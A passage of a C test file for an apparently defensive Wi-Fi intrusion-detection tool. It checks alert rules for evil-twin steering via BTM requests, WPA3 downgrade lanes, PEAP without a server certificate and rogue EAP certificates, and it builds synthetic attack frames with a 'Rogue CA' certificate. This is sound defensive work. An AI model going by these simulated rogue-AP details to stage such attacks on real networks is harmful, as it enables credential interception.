    memcpy(t->twin_bssid, BTM_CAND, 6);
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, BTM_CAND);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "evil-twin=yes") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "aa:bb:cc:dd:ee:21") != NULL);
    btm_clear();
}

static void test_btm_abuse_real_half_candidate_is_not_twin(void) {
    /* Being steered toward the *legitimate* AP of a twin pair is what
     * recovery looks like, not an attack. Matching either half would
     * turn every twin episode into a CRIT.
     *
     * The episode is marked `attributed` (#89): "the candidate is the
     * real one" is only a claim sloth can make when something other
     * than radio physics established which half is which. See the test
     * below for the unattributed case. */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP,   "corp-wifi");
    add_beacon_ap(&s, BTM_CAND, "corp-wifi");
    twin_episode_t *t = &s.twin_episodes[s.twin_episode_count++];
    memset(t, 0, sizeof(*t));
    memcpy(t->real_bssid, BTM_CAND, 6);   /* candidate is the real one */
    memcpy(t->twin_bssid, BTM_AP,   6);
    t->attributed = 1;
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, BTM_CAND);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "evil-twin=no") != NULL);
    btm_clear();
}

/* #89: on an UNATTRIBUTED pair there is no "legitimate half" to steer a
 * client toward — `real_bssid` and `twin_bssid` only hold the pair in
 * canonical order. Reading one of them as exonerating would be reading
 * a sort order as a verdict, so either half counts. */
static void test_btm_abuse_unattributed_pair_matches_either_half(void) {
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP,   "corp-wifi");
    add_beacon_ap(&s, BTM_CAND, "corp-wifi");
    twin_episode_t *t = &s.twin_episodes[s.twin_episode_count++];
    memset(t, 0, sizeof(*t));
    memcpy(t->real_bssid, BTM_CAND, 6);
    memcpy(t->twin_bssid, BTM_AP,   6);
    t->attributed = 0;
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, BTM_CAND);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "evil-twin=yes") != NULL);
    btm_clear();
}

static void test_btm_abuse_source_never_beaconed_reported(void) {
    /* No beacon table entry for the transmitter: it is claiming an
     * authority we have no evidence it holds. Reported in the detail,
     * not escalated — on a hopping sensor "never" means "not while we
     * were listening". */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "source never beaconed") != NULL);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    btm_clear();
}

static void test_btm_abuse_known_source_omits_the_tell(void) {
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "source never beaconed") == NULL);
    btm_clear();
}

static void test_btm_abuse_fabricated_candidate_reported(void) {
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");   /* source known, target not */
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, BTM_CAND);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "candidate never beaconed") != NULL);
    btm_clear();
}

static void test_btm_abuse_my_bssid_is_crit(void) {
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    ownership_add_bssid("aa:bb:cc:dd:ee:20");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "YOUR network") != NULL);
    ownership_clear(); btm_clear();
}

static void test_btm_abuse_rostered_client_is_crit(void) {
    /* An unrostered client being forced somewhere is a finding. One of
     * the operator's own devices being forced is an incident. */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    ownership_add_known_mac("12:34:56:78:9a:bc");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "rostered client") != NULL);
    ownership_clear(); btm_clear();
}

static void test_btm_abuse_dedup_key_is_the_pair(void) {
    /* Two clients forced by the same AP are two findings: the operator
     * needs to know how many devices were moved, and a per-BSSID key
     * would collapse them into one row with a count. */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t STA2[6] = { 0x12, 0x34, 0x56, 0x78, 0x9a, 0xbd };
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    alerts_update(&s);
    feed_btm_reqs(BTM_AP, STA2, BTM_ABUSE_THRESH + 2, 1, NULL);
    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_BTM_ABUSE) n++;
    ASSERT_EQ(n, 2);
    btm_clear();
}

static void test_btm_abuse_reports_total_alongside_imminent(void) {
    /* The operator needs both numbers: how hard the AP is pushing, and
     * how much of that push was forcing. */
    alerts_clear(); btm_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_ap(&s, BTM_AP, "corp-wifi");
    feed_btm_reqs(BTM_AP, BTM_STA, BTM_ABUSE_THRESH, 1, NULL);
    feed_btm_reqs(BTM_AP, BTM_STA, 3, 0, NULL);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BTM_ABUSE);
    ASSERT(idx >= 0);
    char want[32];
    snprintf(want, sizeof(want), "%d/%d req", BTM_ABUSE_THRESH,
             BTM_ABUSE_THRESH + 3);
    ASSERT(strstr(s.alerts[idx].detail, want) != NULL);
    btm_clear();
}


/* ── WPA / PMF downgrade posture (#62) ───────────────────── */

static beacon_ap_t *add_ap(sloth_state_t *s, uint8_t last, const char *ssid,
                           const char *enc, uint32_t akm, int mfp,
                           int observed_secs) {
    beacon_ap_t *a = &s->beacon_aps[s->beacon_count++];
    memset(a, 0, sizeof(*a));
    a->bssid[0] = 0xaa; a->bssid[1] = 0xbb; a->bssid[2] = 0xcc;
    a->bssid[3] = 0xdd; a->bssid[4] = 0xee; a->bssid[5] = last;
    snprintf(a->ssid, sizeof(a->ssid), "%s", ssid);
    snprintf(a->enc,  sizeof(a->enc),  "%s", enc);
    a->akm_bits  = akm;
    a->mfp       = mfp;
    a->first_seen = time(NULL) - observed_secs;
    a->last_seen  = time(NULL);
    return a;
}

static int count_alerts(const sloth_state_t *s, alert_type_t t) {
    int n = 0;
    for (int i = 0; i < s->alert_count; i++) if (s->alerts[i].type == t) n++;
    return n;
}

static void add_cred(sloth_state_t *s, const char *src, const char *dst,
                     uint16_t port, const char *proto, const char *user) {
    cleartext_cred_t *c = &s->cleartext_creds[s->cleartext_cred_count++];
    memset(c, 0, sizeof(*c));
    snprintf(c->src,      sizeof(c->src),      "%s", src);
    snprintf(c->dst,      sizeof(c->dst),      "%s", dst);
    snprintf(c->protocol, sizeof(c->protocol), "%s", proto);
    snprintf(c->username, sizeof(c->username), "%s", user);
    c->dst_port = port;
}

/* Two users on the same max-length IPv6 flow are two exposures. With a
 * 96-byte dedup key the username never made it into the key at all
 * (it starts at byte 120), so the second user collapsed into the first
 * alert's count and was never surfaced. */
static void test_cleartext_cred_ipv6_distinct_users_not_coalesced(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    const char *src = "0000:0000:0000:0000:0000:ffff:192.168.100.200";
    const char *dst = "0000:0000:0000:0000:0000:ffff:192.168.100.201";
    add_cred(&s, src, dst, 110, "POP3", "alice");
    add_cred(&s, src, dst, 110, "POP3", "bob");

    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_CLEARTEXT_CRED), 2);
}

/* ── the pure flag computation ── */

static void test_downgrade_flags_transition_mode(void) {
    beacon_ap_t a; memset(&a, 0, sizeof(a));
    a.akm_bits = RSN_AKM_PSK | RSN_AKM_SAE;
    a.mfp = 2;
    ASSERT(wifi_downgrade_flags(&a) & WPA_DG_TRANSITION_SAE_PSK);
}

static void test_downgrade_flags_pure_wpa3_is_clean(void) {
    beacon_ap_t a; memset(&a, 0, sizeof(a));
    a.akm_bits = RSN_AKM_SAE;
    a.mfp = 2;
    ASSERT_EQ((int)wifi_downgrade_flags(&a), 0);
}

static void test_downgrade_flags_mfp_optional_needs_sae(void) {
    /* MFP-optional is only the Dragonblood primitive on a BSS that
     * offers SAE. A WPA2-PSK AP with MFP capable-not-required is
     * ordinary and already reported by wifi_assess as its own finding —
     * firing here too would double-count every WPA2 network in range. */
    beacon_ap_t a; memset(&a, 0, sizeof(a));
    a.akm_bits = RSN_AKM_PSK; a.mfp = 1;
    ASSERT_EQ((int)(wifi_downgrade_flags(&a) & WPA_DG_MFP_OPTIONAL), 0);
    a.akm_bits = RSN_AKM_SAE;
    ASSERT(wifi_downgrade_flags(&a) & WPA_DG_MFP_OPTIONAL);
}

static void test_downgrade_flags_mfp_off_is_not_this_finding(void) {
    /* mfp==0 is "no MFP at all", a different and older finding. */
    beacon_ap_t a; memset(&a, 0, sizeof(a));
    a.akm_bits = RSN_AKM_SAE; a.mfp = 0;
    ASSERT_EQ((int)(wifi_downgrade_flags(&a) & WPA_DG_MFP_OPTIONAL), 0);
}

static void test_downgrade_flags_wpa1_needs_rsn(void) {
    /* WPA1 on its own is a legacy AP, already reported elsewhere. The
     * finding here is WPA1 *alongside* RSN — TKIP still on offer to
     * anything that asks for it. */
    beacon_ap_t a; memset(&a, 0, sizeof(a));
    a.has_wpa1 = 1; a.akm_bits = 0;
    ASSERT_EQ((int)(wifi_downgrade_flags(&a) & WPA_DG_WPA1_ALONGSIDE), 0);
    a.akm_bits = RSN_AKM_PSK;
    ASSERT(wifi_downgrade_flags(&a) & WPA_DG_WPA1_ALONGSIDE);
}

static void test_downgrade_flags_family_not_substring(void) {
    /* FT-SAE and SAE-EXT-KEY are the SAE lane. A substring test on the
     * display string reported transition mode for a pure FT-SAE BSS. */
    beacon_ap_t a; memset(&a, 0, sizeof(a));
    a.akm_bits = RSN_AKM_FT_SAE; a.mfp = 2;
    ASSERT_EQ((int)wifi_downgrade_flags(&a), 0);
    a.akm_bits = RSN_AKM_FT_SAE | RSN_AKM_FT_PSK;
    ASSERT(wifi_downgrade_flags(&a) & WPA_DG_TRANSITION_SAE_PSK);
}

/* ── the rule ── */

static void test_wpa_downgrade_transition_fires(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x60, "corp", "WPA3", RSN_AKM_PSK | RSN_AKM_SAE, 2, 120);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "WPA2+WPA3 transition") != NULL);
    ASSERT_EQ(strcmp(s.alerts[idx].technique, "T1600"), 0);
}

static void test_wpa_downgrade_observation_floor(void) {
    /* Seen for 5 seconds: a sample caught mid-hop, not a configuration.
     * Without this floor --hop alerts on every AP it brushes past. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x61, "corp", "WPA3", RSN_AKM_PSK | RSN_AKM_SAE, 2, 5);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE), -1);
}

static void test_wpa_downgrade_two_kinds_two_alerts(void) {
    /* An AP offering two lanes is two things to fix. Collapsing them
     * would hide whichever the operator did not read. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *a = add_ap(&s, 0x62, "corp", "WPA3",
                            RSN_AKM_PSK | RSN_AKM_SAE, 1, 120);
    a->has_wpa1 = 1;
    alerts_update(&s);
    ASSERT_EQ(count_alerts(&s, ALERT_TYPE_WPA_DOWNGRADE), 3);
}

static void test_wpa_downgrade_owe_transition_needs_the_pair(void) {
    /* The element on its own is not the finding — the open BSS it
     * points at is the downgrade lane, and without one there is nothing
     * to downgrade to. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *o = add_ap(&s, 0x63, "cafe", "WPA3", RSN_AKM_OWE, 2, 120);
    o->owe_trans = 1;
    /* A same-SSID neighbour that is *not* open. The companion has to be
     * the open lane specifically — without this second AP the test
     * passes against a pairing loop that accepts any neighbour at all. */
    add_ap(&s, 0x6f, "cafe", "WPA2", RSN_AKM_PSK, 2, 120);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE), -1);

    alerts_clear();
    seed_state(&s);
    o = add_ap(&s, 0x63, "cafe", "WPA3", RSN_AKM_OWE, 2, 120);
    o->owe_trans = 1;
    add_ap(&s, 0x64, "cafe", "OPEN", 0, 0, 120);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "OWE transition") != NULL);
}

static void test_wpa_downgrade_my_bssid_is_crit(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x65, "corp", "WPA3", RSN_AKM_PSK | RSN_AKM_SAE, 2, 120);
    ownership_add_bssid("aa:bb:cc:dd:ee:65");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "YOUR network") != NULL);
    ownership_clear();
}

static void test_wpa_downgrade_exercised_lane_is_crit(void) {
    /* The offer standing open is a WARN. A client having taken it —
     * evidence from #60's assoc-request delta — is an incident. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x66, "corp", "WPA3", RSN_AKM_PSK | RSN_AKM_SAE, 2, 120);
    assoc_req_t *r = &s.assoc_reqs[s.assoc_req_count++];
    memset(r, 0, sizeof(*r));
    memcpy(r->bssid, s.beacon_aps[0].bssid, 6);
    r->downgrade_flags = ASSOC_DG_AKM;
    r->ts = time(NULL) - 60;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "took the weak lane") != NULL);
}

static void test_wpa_downgrade_stale_delta_does_not_escalate(void) {
    /* A downgrade from two hours ago is history, not a live incident. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x67, "corp", "WPA3", RSN_AKM_PSK | RSN_AKM_SAE, 2, 120);
    assoc_req_t *r = &s.assoc_reqs[s.assoc_req_count++];
    memset(r, 0, sizeof(*r));
    memcpy(r->bssid, s.beacon_aps[0].bssid, 6);
    r->downgrade_flags = ASSOC_DG_AKM;
    r->ts = time(NULL) - 7200;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_wpa_downgrade_clean_wpa3_is_quiet(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x68, "corp", "WPA3", RSN_AKM_SAE, 2, 120);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WPA_DOWNGRADE), -1);
}


/* ── PEAP no-server-cert rule (#65) ──────────────────────── */

static rogue_radius_ap_t *add_nocert(sloth_state_t *s, uint8_t last,
                                     int sessions, int no_hello) {
    rogue_radius_ap_t *r = &s->rogue_radius[s->rogue_radius_count++];
    memset(r, 0, sizeof(*r));
    r->bssid[0] = 0xde; r->bssid[1] = 0xad; r->bssid[2] = 0xbe;
    r->bssid[3] = 0xef; r->bssid[4] = 0x00; r->bssid[5] = last;
    r->last_nocert_sta[0] = 0x12; r->last_nocert_sta[1] = 0x22;
    r->last_nocert_sta[2] = 0x33; r->last_nocert_sta[3] = 0x44;
    r->last_nocert_sta[4] = 0x55; r->last_nocert_sta[5] = 0x66;
    r->nocert_sessions = sessions;
    r->nocert_no_hello = no_hello;
    r->last_seen = time(NULL);
    return r;
}

static void test_peap_nocert_fires(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_nocert(&s, 0x01, 1, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PEAP_NO_SERVER_CERT);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "no TLS ServerHello") != NULL);
    ASSERT_EQ(strcmp(s.alerts[idx].technique, "T1557"), 0);
}

static void test_peap_nocert_wording_softer_without_hello_miss(void) {
    /* A ServerHello was seen but no Certificate. Same finding, but a
     * large cert chain can also cross an EAP fragment boundary this
     * rule's own single-packet scan does not reassemble (the session
     * assembler that does, #273, is a different module's job) — so
     * the detail must not overclaim. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_nocert(&s, 0x02, 1, 0);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PEAP_NO_SERVER_CERT);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "no Certificate observed") != NULL);
}

static void test_peap_nocert_quiet_when_clean(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_nocert(&s, 0x03, 0, 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PEAP_NO_SERVER_CERT), -1);
}

static void test_peap_nocert_my_bssid_is_crit(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_nocert(&s, 0x04, 1, 1);
    ownership_add_bssid("de:ad:be:ef:00:04");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PEAP_NO_SERVER_CERT);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ownership_clear();
}

static void test_peap_nocert_rostered_client_is_crit(void) {
    /* The CVE's actual population: the operator's own handsets, shipped
     * with a supplicant configuration that accepts an unverified
     * server. A rostered device doing it is the finding that matters. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    add_nocert(&s, 0x05, 1, 1);
    ownership_add_known_mac("12:22:33:44:55:66");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PEAP_NO_SERVER_CERT);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "rostered client") != NULL);
    ownership_clear();
}


/* ── EAP_CERT_CN_MISMATCH (#273 week 4) ────────────────────
 *
 * Builds a real EAP-TLS session through eap_track_observe() — never a
 * shortcut struct assignment — the same raw-bytes convention
 * tests/test_eap_track.c already uses for the sibling sessions, so
 * these tests exercise the actual capture-path-to-rule chain, not a
 * stand-in for it. The DER/TLS builders are duplicated rather than
 * shared, per that file's own comment on the same convention. */

#ifdef WITH_SQLITE

static int ecn_tls_req(uint8_t *f, int type, const uint8_t *tls, int tls_len) {
    f[0] = 0x01; f[1] = 0x03;
    f[2] = 0x00; f[3] = (uint8_t)(6 + tls_len);
    f[4] = (uint8_t)type;
    f[5] = 0x00;
    if (tls_len > 0) memcpy(f + 6, tls, (size_t)tls_len);
    return 6 + tls_len;
}

static int ecn_tls_cert_record(uint8_t *b, const uint8_t *cert, int cert_len) {
    int list_len     = 3 + cert_len;
    int cert_hs_body = 3 + list_len;
    int body         = 4 + cert_hs_body;
    int o = 0;
    b[o++] = 22; b[o++] = 0x03; b[o++] = 0x03;
    b[o++] = (uint8_t)(body >> 8); b[o++] = (uint8_t)(body & 0xff);
    b[o++] = 11;
    b[o++] = (uint8_t)(cert_hs_body >> 16);
    b[o++] = (uint8_t)(cert_hs_body >> 8);
    b[o++] = (uint8_t)(cert_hs_body & 0xff);
    b[o++] = (uint8_t)(list_len >> 16);
    b[o++] = (uint8_t)(list_len >> 8);
    b[o++] = (uint8_t)(list_len & 0xff);
    b[o++] = (uint8_t)(cert_len >> 16);
    b[o++] = (uint8_t)(cert_len >> 8);
    b[o++] = (uint8_t)(cert_len & 0xff);
    memcpy(b + o, cert, (size_t)cert_len);
    o += cert_len;
    return o;
}

static const uint8_t ECN_OID_CN[3] = { 0x55, 0x04, 0x03 };

static size_t ecn_enc_len(size_t n, uint8_t *out) {
    if (n < 0x80) { out[0] = (uint8_t)n; return 1; }
    uint8_t tmp[8]; int k = 0; size_t v = n;
    while (v) { tmp[k++] = (uint8_t)(v & 0xFF); v >>= 8; }
    out[0] = (uint8_t)(0x80 | k);
    for (int i = 0; i < k; i++) out[1 + i] = tmp[k - 1 - i];
    return (size_t)(1 + k);
}

static size_t ecn_put_tlv(uint8_t *buf, size_t pos, uint8_t tag,
                          const uint8_t *content, size_t content_len) {
    uint8_t lb[9];
    size_t ll = ecn_enc_len(content_len, lb);
    buf[pos++] = tag;
    memcpy(buf + pos, lb, ll); pos += ll;
    if (content_len) memcpy(buf + pos, content, content_len);
    return pos + content_len;
}

static size_t ecn_build_name(uint8_t *out, const char *cn) {
    uint8_t atv_inner[256];
    size_t ap = ecn_put_tlv(atv_inner, 0, 0x06, ECN_OID_CN, 3);
    ap = ecn_put_tlv(atv_inner, ap, 0x13, (const uint8_t *)cn, strlen(cn));
    uint8_t atv[256]; size_t at = ecn_put_tlv(atv, 0, 0x30, atv_inner, ap);
    uint8_t rdn[256]; size_t rt = ecn_put_tlv(rdn, 0, 0x31, atv, at);
    return ecn_put_tlv(out, 0, 0x30, rdn, rt);
}

/* Certificate { TBSCertificate { serial, sigalg, issuer, validity,
 * subject, spki } } — the minimum x509_leaf_parse() accepts, same
 * shape as tests/test_eap_track.c :: et_build_cert(). */
static size_t ecn_build_cert(const char *issuer_cn, const char *subject_cn,
                             uint8_t *out) {
    uint8_t tbs[2048]; size_t p = 0;
    static const uint8_t serial[] = { 0x2a };
    p = ecn_put_tlv(tbs, p, 0x02, serial, sizeof serial);
    p = ecn_put_tlv(tbs, p, 0x30, NULL, 0);

    uint8_t issuer[256];
    size_t issuer_len = ecn_build_name(issuer, issuer_cn);
    memcpy(tbs + p, issuer, issuer_len); p += issuer_len;

    static const uint8_t nb[] = "261213000000Z";
    static const uint8_t na[] = "271213000000Z";
    uint8_t vinner[64];
    size_t vp = ecn_put_tlv(vinner, 0, 0x17, nb, sizeof(nb) - 1);
    vp = ecn_put_tlv(vinner, vp, 0x17, na, sizeof(na) - 1);
    uint8_t validity[80]; size_t vlen = ecn_put_tlv(validity, 0, 0x30, vinner, vp);
    memcpy(tbs + p, validity, vlen); p += vlen;

    uint8_t subject[256];
    size_t subject_len = ecn_build_name(subject, subject_cn);
    memcpy(tbs + p, subject, subject_len); p += subject_len;

    p = ecn_put_tlv(tbs, p, 0x30, NULL, 0);

    uint8_t tbs_wrapped[2200];
    size_t twlen = ecn_put_tlv(tbs_wrapped, 0, 0x30, tbs, p);
    return ecn_put_tlv(out, 0, 0x30, tbs_wrapped, twlen);
}

/* Feeds a real AP certificate for (bssid, sta) through eap_track_observe()
 * so it lands in the live session table EAP_CERT_CN_MISMATCH reads. */
static void ecn_feed_cert(const uint8_t bssid[6], const uint8_t sta[6],
                          const char *subject_cn) {
    uint8_t cert[512];
    size_t clen = ecn_build_cert("Rogue CA", subject_cn, cert);
    uint8_t rec[600];
    int rn = ecn_tls_cert_record(rec, cert, (int)clen);
    uint8_t f[700];
    int n = ecn_tls_req(f, EAP_TYPE_PEAP, rec, rn);
    eap_track_observe(bssid, sta, 1, f, n, time(NULL));
}

static int ecn_write_baseline(const char *ssid, const char *subject_cn) {
    eap_baseline_t b; memset(&b, 0, sizeof(b));
    snprintf(b.ssid, sizeof(b.ssid), "%s", ssid);
    snprintf(b.subject_cn, sizeof(b.subject_cn), "%s", subject_cn);
    char err[128];
    return db_eap_baseline_write(&b, err, sizeof(err));
}

/* Opens a fresh temp sqlite file, returns its path (caller db_close()s
 * and unlink()s it). */
static void ecn_open_db(char *path, size_t pathsz) {
    test_tmp_path(path, pathsz, "sloth_eapcertcn_XXXXXX");
    int fd = mkstemp(path);
    if (fd >= 0) close(fd);
    unlink(path);
    db_close();
    ASSERT_EQ(db_open(path), 1);
}

static void test_eap_cert_cn_mismatch_fires_uncorroborated(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x01};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x01};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "evil.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ((int)s.alerts[idx].confidence, 80);
    ASSERT(strstr(s.alerts[idx].detail, "corp-wifi") != NULL);

    db_close(); unlink(path);
}

static void test_eap_cert_cn_mismatch_confidence_95_with_evil_twin(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x02};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x02};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "evil.example");
    evil_twin_taint_mark_for_test(bssid);

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].confidence, 95);
    ASSERT(strstr(s.alerts[idx].detail, "EVIL_TWIN/KARMA_AP") != NULL);

    evil_twin_taint_clear();
    db_close(); unlink(path);
}

static void test_eap_cert_cn_mismatch_confidence_95_with_karma_ap(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x03};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x03};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "evil.example");
    memcpy(s.karma_aps[0].bssid, bssid, 6);
    s.karma_count = 1;

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EAP_CERT_CN_MISMATCH);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].confidence, 95);

    db_close(); unlink(path);
}

static void test_eap_cert_cn_mismatch_quiet_when_cn_matches(void) {
    alerts_clear(); eap_track_clear(); evil_twin_taint_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xe1,0x00,0x00,0x00,0x00,0x04};
    uint8_t sta[6]   = {0x02,0x00,0x00,0x00,0x00,0x04};
    add_beacon(&s, "corp-wifi", bssid, "WPA2");
    ecn_feed_cert(bssid, sta, "radius.corp.example");

    char path[TEST_TMP_MAX];
    ecn_open_db(path, sizeof(path));
    ASSERT_EQ(ecn_write_baseline("corp-wifi", "radius.corp.example"), 0);

